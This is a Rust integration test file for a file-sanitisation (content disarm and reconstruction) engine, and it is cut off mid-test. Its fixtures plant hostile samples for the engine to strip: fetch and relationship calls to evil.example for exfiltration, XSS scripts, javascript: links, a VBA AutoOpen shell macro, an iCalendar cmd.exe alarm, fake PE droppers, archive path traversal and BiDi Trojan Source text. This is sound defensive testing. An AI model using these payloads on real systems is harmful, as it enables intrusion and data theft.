//! End-to-end integration tests for Wave 1 CDR Core Format Expansion (45+ total formats)
//! and RFC 3507 Outbound ICAP Multi-AV Orchestrator:
//!
//! 1. OOXML Templates & Visio (`.vsdm -> .vsdx`, `.potm -> .potx`, `.dotm -> .dotx`) + EPUB 2/3 (`.epub`)
//! 2. Pure-Rust Raster Image Formats (`.ico`, `.ppm`/PNM, `.tga`, `.qoi`)
//! 3. Calendar, Contact & Text Security (`.ics`, `.vcf`, `.txt` Trojan Source/BiDi/ANSI, `.md`)
//! 4. OLE2 / CFB Legacy Office (`.doc`, encrypted fail-closed) & Outlook `.msg` (HTML body + recursive attachments)
//! 5. Modern Archives (`.7z`, `.tar.bz2`, `.tar.xz`, `.tar.zst`, single-file `.gz` & `.zst`)
//! 6. Outbound RFC 3507 ICAP Multi-AV Client (parallel Sophos + ESET mock servers, consensus quorum,
//!    sub-quorum hit, fail-closed outage) + live `GET /api/v4/av/health` + `POST /api/v4/cdr/protect`

use std::collections::BTreeMap;
use std::io::{Cursor, Read, Write};
use std::sync::Arc;

use axum::http::{header, Request, StatusCode};
use base64::engine::general_purpose::STANDARD;
use base64::Engine as _;
use bzip2::write::BzEncoder;
use bzip2::Compression as BzCompression;
use cfb::CompoundFile;
use chrono::Utc;
use flate2::write::GzEncoder;
use flate2::Compression as GzCompression;
use gantry_core::{EngineConfig, GantryEngine};
use gantry_identify::identify_bytes_with_name;
use gantry_markings::{au_pspf_ism_config, ClassificationEngine};
use gantry_models::{
    CdrOutcome, CdrPolicy, FileInfo, ProcessingResultCode, DEFAULT_CLASSIFICATION,
};
use gantry_server::{build_router, AppState};
use gantry_services::{
    check_icap_av_health, protect_bytes, GantryService, IcapMultiAvService, NoopListLookup,
    ServiceRequest, StaticSignatureProvider,
};
use gantry_store::Storage;
use image::{DynamicImage, ImageFormat, Rgba, RgbaImage};
use serde_json::{json, Value};
use sevenz_rust2::{ArchiveEntry, ArchiveReader, ArchiveWriter, Password};
use tar::{Builder as TarBuilder, EntryType as TarEntryType, Header as TarHeader};
use tempfile::tempdir;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpListener;
use tower::ServiceExt;
use zip::write::SimpleFileOptions;
use zip::{CompressionMethod, ZipArchive, ZipWriter};

fn make_zip(entries: &[(&str, &[u8], CompressionMethod)]) -> Vec<u8> {
    let mut buf = Cursor::new(Vec::new());
    {
        let mut zw = ZipWriter::new(&mut buf);
        for &(name, content, method) in entries {
            let opts = SimpleFileOptions::default().compression_method(method);
            zw.start_file(name, opts).unwrap();
            zw.write_all(content).unwrap();
        }
        zw.finish().unwrap();
    }
    buf.into_inner()
}

fn make_tar(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut tb = TarBuilder::new(Vec::new());
    for &(name, data) in entries {
        let mut h = TarHeader::new_ustar();
        h.set_entry_type(TarEntryType::Regular);
        h.set_size(data.len() as u64);
        h.set_mode(0o644);
        h.set_cksum();
        tb.append_data(&mut h, name, Cursor::new(data)).unwrap();
    }
    tb.into_inner().unwrap()
}

fn make_sample_image(w: u32, h: u32) -> DynamicImage {
    let mut img = RgbaImage::new(w, h);
    for y in 0..h {
        for x in 0..w {
            img.put_pixel(x, y, Rgba([(x * 23) as u8, (y * 29) as u8, 190, 255]));
        }
    }
    DynamicImage::ImageRgba8(img)
}

fn assert_pass2_idempotent(bytes: &[u8], filename: &str, policy: &CdrPolicy) {
    let ident = identify_bytes_with_name(bytes, Some(filename));
    let (rep2, out2) = protect_bytes(bytes, &ident.file_type, filename, policy);
    assert_eq!(
        rep2.outcome,
        CdrOutcome::Clean,
        "Pass-2 for {filename} expected Clean, got {:?} (sanitised={:?}, issues={:?})",
        rep2.outcome,
        rep2.sanitisation_items,
        rep2.issue_items
    );
    let out2_bytes = out2.expect("Pass-2 clean output bytes");
    assert_eq!(
        out2_bytes, bytes,
        "Pass-2 for {filename} was not strictly byte-identical"
    );
}

fn make_service_request(
    filename: &str,
    bytes: Vec<u8>,
    endpoints: &str,
    fail_closed: bool,
    min_consensus: u32,
) -> ServiceRequest {
    let ident = identify_bytes_with_name(&bytes, Some(filename));
    let now = Utc::now();
    let mut svc_params = BTreeMap::new();
    let mut icap_map = serde_json::Map::new();
    icap_map.insert("endpoints".to_string(), json!(endpoints));
    icap_map.insert("fail_closed".to_string(), json!(fail_closed));
    icap_map.insert("min_consensus".to_string(), json!(min_consensus));
    svc_params.insert("IcapMultiAv".to_string(), Value::Object(icap_map));

    ServiceRequest {
        sid: "e2e-icap-av-test".to_string(),
        sha256: ident.sha256.clone(),
        file_name: filename.to_string(),
        file_bytes: Arc::new(bytes),
        file_info: FileInfo {
            sha256: ident.sha256,
            sha1: ident.sha1,
            md5: ident.md5,
            ssdeep: ident.ssdeep,
            tlsh: None,
            size: ident.size,
            file_type: ident.file_type,
            mime: Some(ident.mime),
            magic: ident.magic,
            entropy: ident.entropy,
            ascii: ident.ascii,
            hex: ident.hex,
            seen_first: now,
            seen_last: now,
            seen_count: 1,
            classification: DEFAULT_CLASSIFICATION.to_string(),
            expiry_ts: None,
            is_section_image: false,
            is_supplementary: false,
            labels: Vec::new(),
            uri_info: None,
        },
        depth: 0,
        max_depth: 3,
        deep_scan: false,
        service_params: svc_params,
        temp_data: BTreeMap::new(),
        lists: Arc::new(NoopListLookup),
        signatures: Arc::new(StaticSignatureProvider::new(Vec::new())),
    }
}

/// Spawn a realistic RFC 3507 mock ICAP AV server supporting `OPTIONS` and `RESPMOD`.
async fn spawn_mock_icap_av(
    service_banner: &'static str,
    istag: &'static str,
    trigger_needle: &'static [u8],
    header_style: &'static str, // "sophos" -> X-Infection-Found, "eset" -> X-Virus-ID
    threat_name: &'static str,
) -> (String, tokio::task::JoinHandle<()>) {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let handle = tokio::spawn(async move {
        loop {
            let Ok((mut socket, _)) = listener.accept().await else {
                break;
            };
            tokio::spawn(async move {
                let mut buf = Vec::new();
                let mut tmp = [0u8; 4096];
                loop {
                    let n = match socket.read(&mut tmp).await {
                        Ok(0) | Err(_) => break,
                        Ok(n) => n,
                    };
                    buf.extend_from_slice(&tmp[..n]);
                    if buf.starts_with(b"OPTIONS ") && buf.windows(4).any(|w| w == b"\r\n\r\n") {
                        let resp = format!(
                            "ICAP/1.0 200 OK\r\n\
                             Methods: RESPMOD\r\n\
                             Service: {service_banner}\r\n\
                             ISTag: \"{istag}\"\r\n\
                             Allow: 204\r\n\
                             Encapsulated: null-body=0\r\n\r\n"
                        );
                        let _ = socket.write_all(resp.as_bytes()).await;
                        break;
                    }
                    if buf.starts_with(b"RESPMOD ") && buf.windows(5).any(|w| w == b"0\r\n\r\n") {
                        let infected = !trigger_needle.is_empty()
                            && buf
                                .windows(trigger_needle.len())
                                .any(|w| w == trigger_needle);
                        let resp = if infected {
                            let inf_hdr = if header_style == "sophos" {
                                format!(
                                    "X-Infection-Found: Type=0; Resolution=2; Threat={threat_name};\r\n"
                                )
                            } else {
                                format!("X-Virus-ID: {threat_name}\r\n")
                            };
                            format!(
                                "ICAP/1.0 200 OK\r\n\
                                 ISTag: \"{istag}\"\r\n\
                                 {inf_hdr}\
                                 Encapsulated: null-body=0\r\n\r\n"
                            )
                        } else {
                            format!(
                                "ICAP/1.0 204 No Content\r\n\
                                 ISTag: \"{istag}\"\r\n\
                                 Encapsulated: null-body=0\r\n\r\n"
                            )
                        };
                        let _ = socket.write_all(resp.as_bytes()).await;
                        break;
                    }
                }
            });
        }
    });
    (format!("icap://{addr}/avscan"), handle)
}

#[test]
fn wave1_ooxml_visio_templates_and_epub_cdr_e2e() {
    let policy = CdrPolicy::preset_default();

    // 1. Macro-enabled Visio `.vsdm` -> `.vsdx`
    let vsdm = make_zip(&[
        (
            "[Content_Types].xml",
            br#"<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/visio/document.xml" ContentType="application/vnd.ms-visio.drawing.macroEnabled.main+xml"/>
  <Override PartName="/visio/vbaProject.bin" ContentType="application/vnd.ms-office.vbaProject"/>
</Types>"#,
            CompressionMethod::Deflated,
        ),
        (
            "_rels/.rels",
            br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/document" Target="visio/document.xml"/>
</Relationships>"#,
            CompressionMethod::Deflated,
        ),
        (
            "visio/_rels/document.xml.rels",
            br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/>
  <Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://evil.example/exfil" TargetMode="External"/>
</Relationships>"#,
            CompressionMethod::Deflated,
        ),
        (
            "visio/document.xml",
            br#"<?xml version="1.0" encoding="UTF-8"?><VisioDocument><Pages><Page Name="NetArch"/></Pages></VisioDocument>"#,
            CompressionMethod::Deflated,
        ),
        (
            "visio/vbaProject.bin",
            b"\xD0\xCF\x11\xE0FAKE_VBA",
            CompressionMethod::Deflated,
        ),
    ]);
    let ident_v = identify_bytes_with_name(&vsdm, Some("network.vsdm"));
    assert_eq!(ident_v.file_type, "document/office/visio");
    let (rep_v, out_v) = protect_bytes(&vsdm, &ident_v.file_type, "network.vsdm", &policy);
    assert_eq!(rep_v.outcome, CdrOutcome::Sanitised);
    assert_eq!(rep_v.sanitized_filename, "network.vsdx");
    let clean_vsdx = out_v.expect("rebuilt .vsdx");
    let mut vz = ZipArchive::new(Cursor::new(&clean_vsdx)).unwrap();
    assert!(vz.by_name("visio/vbaProject.bin").is_err());
    let mut ct = String::new();
    vz.by_name("[Content_Types].xml")
        .unwrap()
        .read_to_string(&mut ct)
        .unwrap();
    assert!(ct.contains("application/vnd.ms-visio.drawing.main+xml"));
    assert!(!ct.contains("macroEnabled"));
    assert_pass2_idempotent(&clean_vsdx, "network.vsdx", &policy);

    // 2. Macro-enabled PowerPoint template `.potm` -> `.potx`
    let potm = make_zip(&[
        (
            "[Content_Types].xml",
            br#"<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/ppt/presentation.xml" ContentType="application/vnd.ms-powerpoint.template.macroEnabled.main+xml"/>
  <Override PartName="/ppt/vbaProject.bin" ContentType="application/vnd.ms-office.vbaProject"/>
</Types>"#,
            CompressionMethod::Deflated,
        ),
        (
            "_rels/.rels",
            br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="ppt/presentation.xml"/>
</Relationships>"#,
            CompressionMethod::Deflated,
        ),
        (
            "ppt/presentation.xml",
            br#"<?xml version="1.0" encoding="UTF-8"?><p:presentation xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main"/>"#,
            CompressionMethod::Deflated,
        ),
        (
            "ppt/vbaProject.bin",
            b"\xD0\xCF\x11\xE0FAKE_VBA",
            CompressionMethod::Deflated,
        ),
    ]);
    let (rep_p, out_p) = protect_bytes(&potm, "document/office/powerpoint", "deck.potm", &policy);
    assert_eq!(rep_p.outcome, CdrOutcome::Sanitised);
    assert_eq!(rep_p.sanitized_filename, "deck.potx");
    assert_pass2_idempotent(&out_p.unwrap(), "deck.potx", &policy);

    // 3. EPUB 2/3 with XSS chapter + JS asset + PII metadata
    let epub = make_zip(&[
        ("mimetype", b"application/epub+zip", CompressionMethod::Stored),
        (
            "META-INF/container.xml",
            br#"<?xml version="1.0" encoding="UTF-8"?>
<container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container">
  <rootfiles><rootfile full-path="OEBPS/content.opf" media-type="application/oebps-package+xml"/></rootfiles>
</container>"#,
            CompressionMethod::Deflated,
        ),
        (
            "OEBPS/content.opf",
            br#"<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:title>Defence Manual</dc:title>
    <dc:creator>Classified Author PII</dc:creator>
  </metadata>
  <manifest>
    <item id="c1" href="ch1.xhtml" media-type="application/xhtml+xml"/>
    <item id="s1" href="evil.js" media-type="application/javascript"/>
  </manifest>
</package>"#,
            CompressionMethod::Deflated,
        ),
        (
            "OEBPS/ch1.xhtml",
            br#"<html><body onload="steal()"><h1>Chapter 1</h1><script>alert(1)</script><p>Safe briefing content.</p></body></html>"#,
            CompressionMethod::Deflated,
        ),
        (
            "OEBPS/evil.js",
            b"fetch('https://evil.example/leak')",
            CompressionMethod::Deflated,
        ),
    ]);
    let ident_e = identify_bytes_with_name(&epub, Some("manual.epub"));
    assert_eq!(ident_e.file_type, "document/epub");
    let (rep_e, out_e) = protect_bytes(&epub, &ident_e.file_type, "manual.epub", &policy);
    assert_eq!(rep_e.outcome, CdrOutcome::Sanitised);
    assert_eq!(rep_e.engine, "epub-cdr");
    let clean_epub = out_e.expect("rebuilt .epub");
    let mut ez = ZipArchive::new(Cursor::new(&clean_epub)).unwrap();
    assert_eq!(ez.by_index(0).unwrap().name().unwrap(), "mimetype");
    assert_eq!(
        ez.by_index(0).unwrap().compression(),
        CompressionMethod::Stored
    );
    assert!(ez.by_name("OEBPS/evil.js").is_err());
    let mut ch1 = String::new();
    ez.by_name("OEBPS/ch1.xhtml")
        .unwrap()
        .read_to_string(&mut ch1)
        .unwrap();
    assert!(!ch1.contains("<script") && !ch1.contains("onload"));
    assert!(ch1.contains("Safe briefing content."));
    let mut opf = String::new();
    ez.by_name("OEBPS/content.opf")
        .unwrap()
        .read_to_string(&mut opf)
        .unwrap();
    assert!(!opf.contains("Classified Author PII") && !opf.contains("evil.js"));
    assert_pass2_idempotent(&clean_epub, "manual.epub", &policy);
}

#[test]
fn wave1_new_raster_images_ico_pnm_tga_qoi_cdr_e2e() {
    let policy = CdrPolicy::preset_default();
    let img = make_sample_image(16, 16);

    // 1. ICO + trailing polyglot
    let mut ico_buf = Cursor::new(Vec::new());
    img.to_rgba8()
        .write_to(&mut ico_buf, ImageFormat::Ico)
        .unwrap();
    let mut dirty_ico = ico_buf.into_inner();
    dirty_ico.extend_from_slice(b"TRAILING_ICO_PAYLOAD_XYZ");
    let ident_ico = identify_bytes_with_name(&dirty_ico, Some("app.ico"));
    assert_eq!(ident_ico.file_type, "image/icon");
    let (rep_ico, out_ico) = protect_bytes(&dirty_ico, &ident_ico.file_type, "app.ico", &policy);
    assert_eq!(rep_ico.outcome, CdrOutcome::Sanitised);
    let clean_ico = out_ico.unwrap();
    assert!(!clean_ico.windows(12).any(|w| w == b"TRAILING_ICO"));
    assert_pass2_idempotent(&clean_ico, "app.ico", &policy);

    // 2. PNM/PPM with PII comment
    let mut dirty_ppm = b"P6\n# Created by SECRET-OPERATOR GPS=35.28S\n4 4\n255\n".to_vec();
    dirty_ppm.extend(vec![120u8; 4 * 4 * 3]);
    let ident_ppm = identify_bytes_with_name(&dirty_ppm, Some("scan.ppm"));
    assert_eq!(ident_ppm.file_type, "image/pnm");
    let (rep_ppm, out_ppm) = protect_bytes(&dirty_ppm, &ident_ppm.file_type, "scan.ppm", &policy);
    assert_eq!(rep_ppm.outcome, CdrOutcome::Sanitised);
    let clean_ppm = out_ppm.unwrap();
    assert!(!clean_ppm.windows(15).any(|w| w == b"SECRET-OPERATOR"));
    assert_pass2_idempotent(&clean_ppm, "scan.ppm", &policy);

    // 3. TGA with Image ID metadata
    let mut tga_buf = Cursor::new(Vec::new());
    img.to_rgb8()
        .write_to(&mut tga_buf, ImageFormat::Tga)
        .unwrap();
    let mut dirty_tga = tga_buf.into_inner();
    let meta_id = b"SECRET-TGA-META";
    dirty_tga[0] = meta_id.len() as u8;
    dirty_tga.splice(18..18, meta_id.iter().copied());
    let (rep_tga, out_tga) = protect_bytes(&dirty_tga, "image/tga", "tex.tga", &policy);
    assert_eq!(rep_tga.outcome, CdrOutcome::Sanitised);
    let clean_tga = out_tga.unwrap();
    assert!(!clean_tga.windows(15).any(|w| w == b"SECRET-TGA-META"));
    assert_pass2_idempotent(&clean_tga, "tex.tga", &policy);

    // 4. QOI + trailing polyglot
    let mut qoi_buf = Cursor::new(Vec::new());
    img.to_rgba8()
        .write_to(&mut qoi_buf, ImageFormat::Qoi)
        .unwrap();
    let mut dirty_qoi = qoi_buf.into_inner();
    dirty_qoi.extend_from_slice(b"HIDDEN_QOI_TAIL");
    let ident_qoi = identify_bytes_with_name(&dirty_qoi, Some("frame.qoi"));
    assert_eq!(ident_qoi.file_type, "image/qoi");
    let (rep_qoi, out_qoi) = protect_bytes(&dirty_qoi, &ident_qoi.file_type, "frame.qoi", &policy);
    assert_eq!(rep_qoi.outcome, CdrOutcome::Sanitised);
    let clean_qoi = out_qoi.unwrap();
    assert!(!clean_qoi.windows(15).any(|w| w == b"HIDDEN_QOI_TAIL"));
    assert_pass2_idempotent(&clean_qoi, "frame.qoi", &policy);
}

#[test]
fn wave1_ics_vcf_txt_and_markdown_cdr_e2e() {
    let policy = CdrPolicy::preset_default();

    // 1. iCalendar (.ics)
    let dirty_ics = concat!(
        "BEGIN:VCALENDAR\r\n",
        "VERSION:2.0\r\n",
        "X-TRACKING-ID:secret-123\r\n",
        "BEGIN:VEVENT\r\n",
        "SUMMARY:Briefing \u{202E}Meeting\r\n",
        "ATTACH;FMTTYPE=application/octet-stream:https://evil.example/drop.exe\r\n",
        "X-ALT-DESC;FMTTYPE=text/html:<script>alert(1)</script>\r\n",
        "URL:javascript:alert(1)\r\n",
        "BEGIN:VALARM\r\n",
        "ACTION:PROCEDURE\r\n",
        "ATTACH:cmd.exe\r\n",
        "END:VALARM\r\n",
        "END:VEVENT\r\n",
        "END:VCALENDAR\r\n"
    )
    .as_bytes();
    let ident_ics = identify_bytes_with_name(dirty_ics, Some("invite.ics"));
    assert_eq!(ident_ics.file_type, "text/calendar");
    let (rep_ics, out_ics) = protect_bytes(dirty_ics, &ident_ics.file_type, "invite.ics", &policy);
    assert_eq!(rep_ics.outcome, CdrOutcome::Sanitised);
    let clean_ics = out_ics.unwrap();
    let s_ics = String::from_utf8(clean_ics.clone()).unwrap();
    assert!(s_ics.contains("SUMMARY:Briefing Meeting"));
    assert!(
        !s_ics.contains("PROCEDURE")
            && !s_ics.contains("ATTACH")
            && !s_ics.contains("X-ALT-DESC")
            && !s_ics.contains("X-TRACKING-ID")
    );
    assert_pass2_idempotent(&clean_ics, "invite.ics", &policy);

    // 2. vCard (.vcf)
    let dirty_vcf = concat!(
        "BEGIN:VCARD\r\n",
        "VERSION:3.0\r\n",
        "FN:Jane Analyst\r\n",
        "EMAIL:jane@agency.gov.au\r\n",
        "PHOTO;VALUE=URI:https://evil.example/pixel.png\r\n",
        "URL:javascript:alert(1)\r\n",
        "X-CUSTOM-LEAK:secret\r\n",
        "END:VCARD\r\n"
    )
    .as_bytes();
    let ident_vcf = identify_bytes_with_name(dirty_vcf, Some("contact.vcf"));
    assert_eq!(ident_vcf.file_type, "text/vcard");
    let (rep_vcf, out_vcf) = protect_bytes(dirty_vcf, &ident_vcf.file_type, "contact.vcf", &policy);
    assert_eq!(rep_vcf.outcome, CdrOutcome::Sanitised);
    let clean_vcf = out_vcf.unwrap();
    let s_vcf = String::from_utf8(clean_vcf.clone()).unwrap();
    assert!(s_vcf.contains("FN:Jane Analyst") && s_vcf.contains("EMAIL:jane@agency.gov.au"));
    assert!(
        !s_vcf.contains("PHOTO")
            && !s_vcf.contains("javascript:")
            && !s_vcf.contains("X-CUSTOM-LEAK")
    );
    assert_pass2_idempotent(&clean_vcf, "contact.vcf", &policy);

    // 3. Plain text with Trojan Source BiDi + Unicode Tag covert channel + ANSI escape
    let dirty_txt = "Safe \u{202E}text\u{E0041}\u{E0042} \x1b[31mRED\x1b[0m line.\n".as_bytes();
    let (rep_txt, out_txt) = protect_bytes(dirty_txt, "text/plain", "notes.txt", &policy);
    assert_eq!(rep_txt.outcome, CdrOutcome::Sanitised);
    let clean_txt = out_txt.unwrap();
    assert_eq!(
        String::from_utf8(clean_txt.clone()).unwrap(),
        "Safe text RED line.\n"
    );
    assert_pass2_idempotent(&clean_txt, "notes.txt", &policy);

    // 4. Markdown with XSS & javascript: link
    let dirty_md = b"# Report\n<script>alert(1)</script>\nSee [link](javascript:evil()) now.\n";
    let ident_md = identify_bytes_with_name(dirty_md, Some("readme.md"));
    let (rep_md, out_md) = protect_bytes(dirty_md, &ident_md.file_type, "readme.md", &policy);
    assert_eq!(rep_md.outcome, CdrOutcome::Sanitised);
    let clean_md = out_md.unwrap();
    let s_md = String::from_utf8(clean_md.clone()).unwrap();
    assert!(
        s_md.contains("# Report") && !s_md.contains("<script>") && !s_md.contains("javascript:")
    );
    assert_pass2_idempotent(&clean_md, "readme.md", &policy);
}

#[test]
fn wave1_ole2_doc_encrypted_and_outlook_msg_cdr_e2e() {
    let policy = CdrPolicy::preset_default();

    // 1. Legacy OLE2 .doc with VBA macros, embedded OLE object, and SummaryInformation PII
    let doc_bytes = {
        let mut cur = Cursor::new(Vec::new());
        {
            let mut comp = CompoundFile::create(&mut cur).unwrap();
            comp.create_stream("/WordDocument")
                .unwrap()
                .write_all(b"LEGACY_WORD_BODY_SAFE")
                .unwrap();
            comp.create_storage_all("/Macros/VBA").unwrap();
            comp.create_stream("/Macros/VBA/Module1")
                .unwrap()
                .write_all(b"Sub AutoOpen(): Shell \"calc.exe\": End Sub")
                .unwrap();
            comp.create_storage_all("/ObjectPool/MBD0001").unwrap();
            comp.create_stream("/ObjectPool/MBD0001/\x01Ole10Native")
                .unwrap()
                .write_all(b"MZ_EMBEDDED_DROPPER")
                .unwrap();
            comp.create_stream("/\x05SummaryInformation")
                .unwrap()
                .write_all(b"SECRET_AUTHOR_PII")
                .unwrap();
            comp.flush().unwrap();
        }
        cur.into_inner()
    };
    let ident_doc = identify_bytes_with_name(&doc_bytes, Some("legacy.doc"));
    assert_eq!(ident_doc.file_type, "document/office/word");
    let (rep_doc, out_doc) = protect_bytes(&doc_bytes, &ident_doc.file_type, "legacy.doc", &policy);
    assert_eq!(rep_doc.outcome, CdrOutcome::Sanitised);
    assert_eq!(rep_doc.engine, "ole2-cdr");
    let clean_doc = out_doc.expect("rebuilt clean .doc");
    let mut check_comp = CompoundFile::open(Cursor::new(&clean_doc)).unwrap();
    assert!(check_comp.open_stream("/WordDocument").is_ok());
    assert!(check_comp.open_stream("/Macros/VBA/Module1").is_err());
    assert!(check_comp
        .open_stream("/ObjectPool/MBD0001/\x01Ole10Native")
        .is_err());
    assert!(check_comp.open_stream("/\x05SummaryInformation").is_err());
    assert_pass2_idempotent(&clean_doc, "legacy.doc", &policy);

    // 2. Encrypted OLE2 Office document -> fail closed with PasswordProtectedDocument (15)
    let enc_ole = {
        let mut cur = Cursor::new(Vec::new());
        {
            let mut comp = CompoundFile::create(&mut cur).unwrap();
            comp.create_stream("/EncryptionInfo")
                .unwrap()
                .write_all(b"ENCINFO")
                .unwrap();
            comp.create_stream("/EncryptedPackage")
                .unwrap()
                .write_all(b"CIPHERTEXT")
                .unwrap();
            comp.flush().unwrap();
        }
        cur.into_inner()
    };
    let (rep_enc, out_enc) = protect_bytes(
        &enc_ole,
        "document/office/passwordprotected",
        "locked.docx",
        &policy,
    );
    assert_eq!(rep_enc.outcome, CdrOutcome::Disallowed);
    assert_eq!(
        rep_enc.result_code,
        ProcessingResultCode::PasswordProtectedDocument.code()
    );
    assert!(out_enc.is_none());

    // 3. Outlook `.msg` with XSS HTML body + dirty HTML attachment + PE executable attachment
    let encode_u16 =
        |s: &str| -> Vec<u8> { s.encode_utf16().flat_map(|u| u.to_le_bytes()).collect() };
    let msg_bytes = {
        let mut cur = Cursor::new(Vec::new());
        {
            let mut comp = CompoundFile::create(&mut cur).unwrap();
            comp.create_stream("/__properties_version1.0")
                .unwrap()
                .write_all(&[0u8; 32])
                .unwrap();
            comp.create_stream("/__substg1.0_10130102")
                .unwrap()
                .write_all(b"<html><body><script>pwn()</script><p>Email body</p></body></html>")
                .unwrap();
            comp.create_storage_all("/__attach_version1.0_#00000000")
                .unwrap();
            comp.create_stream("/__attach_version1.0_#00000000/__substg1.0_3707001F")
                .unwrap()
                .write_all(&encode_u16("brief.html"))
                .unwrap();
            comp.create_stream("/__attach_version1.0_#00000000/__substg1.0_37010102")
                .unwrap()
                .write_all(
                    b"<html><body><script>evil()</script><p>Attachment text</p></body></html>",
                )
                .unwrap();
            comp.create_storage_all("/__attach_version1.0_#00000001")
                .unwrap();
            comp.create_stream("/__attach_version1.0_#00000001/__substg1.0_3707001F")
                .unwrap()
                .write_all(&encode_u16("dropper.exe"))
                .unwrap();
            comp.create_stream("/__attach_version1.0_#00000001/__substg1.0_37010102")
                .unwrap()
                .write_all(b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xFF\xFF")
                .unwrap();
            comp.flush().unwrap();
        }
        cur.into_inner()
    };
    let ident_msg = identify_bytes_with_name(&msg_bytes, Some("dispatch.msg"));
    assert_eq!(ident_msg.file_type, "document/email/msg");
    let (rep_msg, out_msg) =
        protect_bytes(&msg_bytes, &ident_msg.file_type, "dispatch.msg", &policy);
    assert_eq!(rep_msg.outcome, CdrOutcome::Sanitised);
    let clean_msg = out_msg.expect("rebuilt .msg");
    let mut msg_c = CompoundFile::open(Cursor::new(&clean_msg)).unwrap();
    let mut body_out = String::new();
    msg_c
        .open_stream("/__substg1.0_10130102")
        .unwrap()
        .read_to_string(&mut body_out)
        .unwrap();
    assert!(body_out.contains("Email body") && !body_out.contains("<script>"));
    let mut att_out = String::new();
    msg_c
        .open_stream("/__attach_version1.0_#00000000/__substg1.0_37010102")
        .unwrap()
        .read_to_string(&mut att_out)
        .unwrap();
    assert!(att_out.contains("Attachment text") && !att_out.contains("<script>"));
    // Executable attachment storage was stripped completely
    assert!(msg_c
        .open_stream("/__attach_version1.0_#00000001/__substg1.0_37010102")
        .is_err());
    assert_pass2_idempotent(&clean_msg, "dispatch.msg", &policy);
}

#[test]
fn wave1_modern_archives_7z_bz2_xz_zst_and_single_gz_cdr_e2e() {
    let policy = CdrPolicy::preset_default();
    let dirty_html =
        b"<html><body><script>alert(1)</script><p>Clean archive content</p></body></html>";
    let fake_pe = b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xFF\xFF\x00\x00";

    // 1. 7-Zip (`.7z`) containing dirty HTML + traversal path + PE executable
    let sz_bytes = {
        let mut w = ArchiveWriter::new(Cursor::new(Vec::new())).unwrap();
        w.push_archive_entry(
            ArchiveEntry::new_file("../../evil.html"),
            Some(Cursor::new(dirty_html.as_slice())),
        )
        .unwrap();
        w.push_archive_entry(
            ArchiveEntry::new_file("bin/dropper.exe"),
            Some(Cursor::new(fake_pe.as_slice())),
        )
        .unwrap();
        w.finish().unwrap().into_inner()
    };
    let ident_7z = identify_bytes_with_name(&sz_bytes, Some("bundle.7z"));
    assert_eq!(ident_7z.file_type, "archive/7-zip");
    let (rep_7z, out_7z) = protect_bytes(&sz_bytes, &ident_7z.file_type, "bundle.7z", &policy);
    assert_eq!(rep_7z.outcome, CdrOutcome::Sanitised);
    assert_eq!(rep_7z.engine, "7z-cdr");
    let clean_7z = out_7z.expect("rebuilt .7z");
    let mut r7 = ArchiveReader::new(Cursor::new(&clean_7z), Password::empty()).unwrap();
    let mut seen = Vec::new();
    r7.for_each_entries(|e, r| {
        let mut data = Vec::new();
        r.read_to_end(&mut data).unwrap();
        seen.push((e.name.clone(), String::from_utf8_lossy(&data).into_owned()));
        Ok(true)
    })
    .unwrap();
    assert_eq!(seen.len(), 1);
    assert_eq!(seen[0].0, "evil.html");
    assert!(seen[0].1.contains("Clean archive content") && !seen[0].1.contains("<script>"));
    assert_pass2_idempotent(&clean_7z, "bundle.7z", &policy);

    // 2. `.tar.bz2`
    let raw_tar = make_tar(&[("brief.html", dirty_html), ("drop.exe", fake_pe)]);
    let bz2_bytes = {
        let mut enc = BzEncoder::new(Vec::new(), BzCompression::default());
        enc.write_all(&raw_tar).unwrap();
        enc.finish().unwrap()
    };
    let (rep_bz2, out_bz2) = protect_bytes(&bz2_bytes, "archive/bzip2", "pkg.tar.bz2", &policy);
    assert_eq!(rep_bz2.outcome, CdrOutcome::Sanitised);
    assert_eq!(rep_bz2.engine, "bzip2-cdr");
    assert_pass2_idempotent(&out_bz2.unwrap(), "pkg.tar.bz2", &policy);

    // 3. `.tar.xz`
    let xz_bytes = {
        let mut out = Vec::new();
        lzma_rs::xz_compress(&mut Cursor::new(&raw_tar), &mut out).unwrap();
        out
    };
    let (rep_xz, out_xz) = protect_bytes(&xz_bytes, "archive/xz", "pkg.tar.xz", &policy);
    assert_eq!(rep_xz.outcome, CdrOutcome::Sanitised);
    assert_eq!(rep_xz.engine, "xz-cdr");
    assert_pass2_idempotent(&out_xz.unwrap(), "pkg.tar.xz", &policy);

    // 4. `.tar.zst`
    let zst_bytes = zstd::stream::encode_all(Cursor::new(&raw_tar), 3).unwrap();
    let (rep_zst, out_zst) = protect_bytes(&zst_bytes, "archive/zstd", "pkg.tar.zst", &policy);
    assert_eq!(rep_zst.outcome, CdrOutcome::Sanitised);
